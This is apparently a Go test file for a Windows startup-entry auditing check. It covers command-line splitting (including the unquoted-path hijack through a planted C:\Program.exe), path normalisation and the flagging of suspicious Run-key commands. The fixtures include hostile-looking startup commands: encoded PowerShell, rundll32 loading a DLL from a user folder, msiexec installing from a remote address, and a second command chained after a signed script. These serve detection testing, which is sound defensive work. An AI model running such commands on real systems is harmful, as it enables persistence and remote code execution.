// Copyright (c) 2026 Terry PASSAVE. Tous droits réservés.

package checks

import (
	"strings"
	"testing"
)

func TestDecouperCommande(t *testing.T) {
	presents := map[string]bool{
		`C:\Program Files\Outil\outil.exe`: true,
		`C:\Apps\mon.outil 2\a.exe`:        true,
	}
	existe := func(p string) bool { return presents[p] }
	cas := []struct{ commande, programme, arguments string }{
		{`"C:\Program Files\Outil\outil.exe" --silencieux`, `C:\Program Files\Outil\outil.exe`, `--silencieux`},
		{`C:\Program Files\Outil\outil.exe --silencieux`, `C:\Program Files\Outil\outil.exe`, `--silencieux`},
		{`C:\Program Files\Outil\outil --silencieux`, `C:\Program Files\Outil\outil`, `--silencieux`},
		{`C:\Apps\mon.outil 2\a.exe`, `C:\Apps\mon.outil 2\a.exe`, ``},
		{`C:\Absent ici\b.exe /x`, `C:\Absent ici\b.exe`, `/x`},
		{`rundll32 x.dll,Run`, `rundll32`, `x.dll,Run`},
		{`"C:\sans fin`, `C:\sans fin`, ``},
		{``, ``, ``},
	}
	for _, c := range cas {
		if p, a := decouperCommande(c.commande, existe); p != c.programme || a != c.arguments {
			t.Errorf("%s : %q et %q, attendu %q et %q", c.commande, p, a, c.programme, c.arguments)
		}
	}

	// Windows essaie la coupure la plus courte d'abord: un C:\Program.exe posé là
	// est lancé à la place du programme annoncé.
	presents[`C:\Program.exe`] = true
	if p, _ := decouperCommande(`C:\Program Files\Outil\outil.exe`, existe); p != `C:\Program` {
		t.Errorf("programme réellement lancé = %q", p)
	}
}

func TestNormaliserChemin(t *testing.T) {
	for entree, attendu := range map[string]string{
		`C:\Program Files\..\Users\a\x.exe`: `C:\Users\a\x.exe`,
		`C:/Users/a/x.exe`:                  `C:\Users\a\x.exe`,
		`C:\..\..\x.exe`:                    `C:\x.exe`,
		`C:\Windows\x.exe`:                  `C:\Windows\x.exe`,
	} {
		if got := normaliserChemin(entree); got != attendu {
			t.Errorf("%s : %s, attendu %s", entree, got, attendu)
		}
	}
}

func TestJugerDemarrage(t *testing.T) {
	signataires := map[string]string{
		`c:\users\élise martin\appdata\local\outil\maj.exe`:                        "Éditeur",
		`c:\users\élise martin\scripts\signe.ps1`:                                  "Éditeur",
		`c:\users\public\invite.exe`:                                               "Microsoft Windows",
		`c:\programdata\microsoft\windows defender\platform\4.18.1-0\mpcmdrun.exe`: "Microsoft Windows",
		`c:\windows\system32\windowspowershell\v1.0\powershell.exe`:                "Microsoft Windows",
		`c:\windows\system32\rundll32.exe`:                                         "Microsoft Windows",
		`c:\users\élise martin\appdata\local\programs\python\python312\python.exe`: "Python Software Foundation",
	}
	verifier := func([]string) (map[string]string, bool) { return signataires, true }
	panne := func([]string) (map[string]string, bool) { return nil, false }
	const posh = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

	cas := []struct{ commande, attendu, preuve string }{
		{`C:\Windows\system32\SecurityHealthSystray.exe`, "RUN-INV", ""},
		{`"C:\Program Files\Outil\outil.exe" --journal C:\ProgramData\Outil\x.log`, "RUN-INV", ""},
		{`"%LOCALAPPDATA%\Outil\maj.exe" --min`, "RUN-SIGNED RUN-INV", "[signé : Éditeur]"},
		{`"C:\Program Files\..\Users\Public\x.exe"`, "RUN-SUSP RUN-INV", "non signé"},
		{`C:\PROGRA~3\x.exe`, "RUN-SUSP RUN-INV", "non signé"},
		{`\\192.0.2.1\partage\x.exe`, "RUN-SUSP RUN-INV", "non signé"},
		{`C:\Users\Public\invite.exe /c x`, "RUN-SUSP RUN-INV", "programme de Windows copié"},
		{`"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1-0\MpCmdRun.exe" -x`, "RUN-SIGNED RUN-INV", ""},

		// La signature de l'interpréteur ne répond pas de ce qu'il lance.
		{posh + ` -enc SQBFAFgAIAAoAE4AZQB3AC0A`, "RUN-SUSP RUN-INV", "encodée"},
		{posh + ` -File C:\Users\Public\x.ps1`, "RUN-SUSP RUN-INV", `fichier jugé : C:\Users\Public\x.ps1`},
		{posh + ` -File "C:\Users\Élise Martin\scripts\signe.ps1"`, "RUN-SIGNED RUN-INV", `fichier jugé : C:\Users\Élise Martin\scripts\signe.ps1`},
		{posh + ` -c "C:\Users\Élise Martin\scripts\signe.ps1; C:\x.exe"`, "RUN-SUSP RUN-INV", "emplacement modifiable"},
		{posh + ` "C:\Users\Élise Martin\scripts\signe.ps1" C:\Users\Public\x.exe`, "RUN-SUSP RUN-INV", "emplacement modifiable"},
		{`wscript /e:jscript "%LOCALAPPDATA%\Outil\maj.exe"`, "RUN-SUSP RUN-INV", "emplacement modifiable"},
		{`C:\Windows\System32\rundll32.exe %LOCALAPPDATA%\x.dll,Run`, "RUN-SUSP RUN-INV", "rundll32"},
		{`"%LOCALAPPDATA%\Programs\Python\Python312\python.exe" "%LOCALAPPDATA%\x.py"`, "RUN-SUSP RUN-INV", "interpréteur"},
		{`python3.12.exe C:/Users/Public/x.py`, "RUN-SUSP RUN-INV", "fichier jugé"},
		{`msiexec /i https://192.0.2.1/x.msi /qn`, "RUN-SUSP RUN-INV", "adresse"},
		{`pcalua -a C:\Users\Public\x.exe`, "RUN-SUSP RUN-INV", "fichier jugé"},
	}
	for _, c := range cas {
		res := jugerDemarrage("Essai\tREG_SZ\t"+c.commande+"\nFIN", systemeEssai(), verifier)
		if got := ids(res); got != c.attendu {
			t.Errorf("%s : %s, attendu %s", c.commande, got, c.attendu)
			continue
		}
		if !strings.Contains(strings.Join(res[0].Evidence, "\n"), c.preuve) {
			t.Errorf("%s : preuve %q sans %q", c.commande, res[0].Evidence, c.preuve)
		}
	}

	const locale = "A\tREG_EXPAND_SZ\t%LOCALAPPDATA%\\Outil\\maj.exe\nFIN"
	for nom, c := range map[string]struct {
		sortie  string
		attendu string
	}{
		"vérification en panne": {locale, "RUN-UNKNOWN! RUN-INV"},
		"aucune entrée":         {"FIN", "RUN-INV"},
		"lecture interrompue":   {"A\tREG_SZ\tC:\\Windows\\x.exe", "RUN-UNKNOWN!"},
		"forme inattendue":      {"A    REG_SZ    x\nFIN", "RUN-UNKNOWN!"},
		"sortie vide":           {"", "RUN-UNKNOWN!"},
		"valeur cachée":         {"?x\tCACHEE\t\nFIN", "RUN-SUSP RUN-INV"},
		"valeur vide":           {"A\tREG_SZ\t\r\nFIN", "RUN-INV"},
	} {
		if got := ids(jugerDemarrage(c.sortie, systemeEssai(), panne)); got != c.attendu {
			t.Errorf("%s : %s, attendu %s", nom, got, c.attendu)
		}
	}
}
